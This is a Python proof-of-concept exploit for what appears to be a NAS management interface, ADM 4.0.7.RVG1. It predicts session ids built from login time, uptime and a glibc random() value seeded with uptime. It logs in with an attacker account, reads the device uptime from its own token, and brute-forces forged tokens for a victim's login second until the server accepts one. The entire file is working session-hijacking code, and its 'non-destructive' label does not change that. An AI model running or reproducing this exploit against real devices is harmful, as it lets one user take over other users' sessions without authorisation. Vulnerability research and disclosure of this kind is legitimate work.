#!/usr/bin/env python3
"""ADM 4.0.7.RVG1 predictable session-id PoC.

The ADM session id is Base64([login time_t (4B LE)][uptime ms (4B LE)]
[glibc random() seeded with that uptime (4B LE)]) with '+' -> '-' and '/' -> '.'.
The uptime is readable from any session id, so an attacker with any account can
recompute the session id of a victim whose login second is known (or guessed).
Revive_Session does not bind the token to an address, so the forged token works
from any client.

Non-destructive: the tool logs in as the attacker account, derives candidate
tokens and performs read-only GET requests.
"""
import argparse, base64, ctypes, json, struct, time, urllib.parse, urllib.request
from concurrent.futures import ThreadPoolExecutor, as_completed

libc = ctypes.CDLL("libc.so.6")
libc.random.restype = ctypes.c_long
libc.srandom.argtypes = [ctypes.c_uint]

def glibc_random(seed):
    libc.srandom(ctypes.c_uint(seed & 0x7FFFFFFF))
    return libc.random()

def b64e(raw):
    return base64.b64encode(raw).decode().replace("+", "-").replace("/", ".")

def decode_sid(sid):
    s = sid.replace("-", "+").replace(".", "/")
    s += "=" * ((4 - len(s) % 4) % 4)
    raw = base64.b64decode(s)
    if len(raw) != 12:
        raise ValueError("unexpected sid length")
    return struct.unpack("<III", raw)

def http(url, data=None, timeout=15):
    req = urllib.request.Request(url, data=data)
    with urllib.request.urlopen(req, timeout=timeout) as r:
        return r.read().decode("utf-8", "replace")

def login(base, account, password):
    body = urllib.parse.urlencode(
        {"act": "login", "account": account, "password": password, "stay": "1"}
    ).encode()
    out = http(base + "/portal/apis/login.cgi", body)
    obj = json.loads(out[out.index("{"):])
    if not obj.get("success"):
        raise SystemExit("login failed: %s" % obj)
    return obj["sid"]

def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", required=True, help="e.g. http://192.0.2.10:8000")
    ap.add_argument("--attacker", required=True)
    ap.add_argument("--password", required=True)
    ap.add_argument("--victim-time", type=int, required=True,
                    help="victim login time (epoch seconds)")
    ap.add_argument("--window", type=int, default=4001,
                    help="millisecond candidates (default 4001)")
    ap.add_argument("--check-path", default="/portal/apis/settings/general.cgi")
    ap.add_argument("--check-query", default="act=get&tab=Basic")
    ap.add_argument("--threads", type=int, default=8,
                    help="parallel candidate requests (default 8)")
    args = ap.parse_args()

    base = args.target.rstrip("/")
    own = login(base, args.attacker, args.password)
    t_own, uptime, rnd = decode_sid(own)
    print("[+] attacker sid      :", own)
    print("[+] login time        :", t_own)
    print("[+] NAS uptime (ms)   :", uptime)
    print("[+] random(uptime) ok :", glibc_random(uptime) == rnd)

    def try_one(m):
        seed = (uptime + (args.victim_time - t_own) * 1000 + m) & 0x7FFFFFFF
        cand = b64e(struct.pack("<III", args.victim_time, seed, glibc_random(seed)))
        url = "%s%s?sid=%s&%s" % (base, args.check_path, cand, args.check_query)
        try:
            out = http(url)
        except Exception:
            return None
        if '"success":true' in out.replace(" ", ""):
            return cand, out
        return None

    start = -args.window // 2
    with ThreadPoolExecutor(max_workers=args.threads) as pool:
        futures = [pool.submit(try_one, m) for m in range(start, start + args.window)]
        for fut in as_completed(futures):
            res = fut.result()
            if res:
                cand, out = res
                print("[+] forged session id :", cand)
                print("[+] decoded fields    :", decode_sid(cand))
                print("[+] server response   :", out.strip()[:300])
                return
    raise SystemExit("[-] no candidate accepted; widen --window or check --victim-time")

if __name__ == "__main__":
    main()
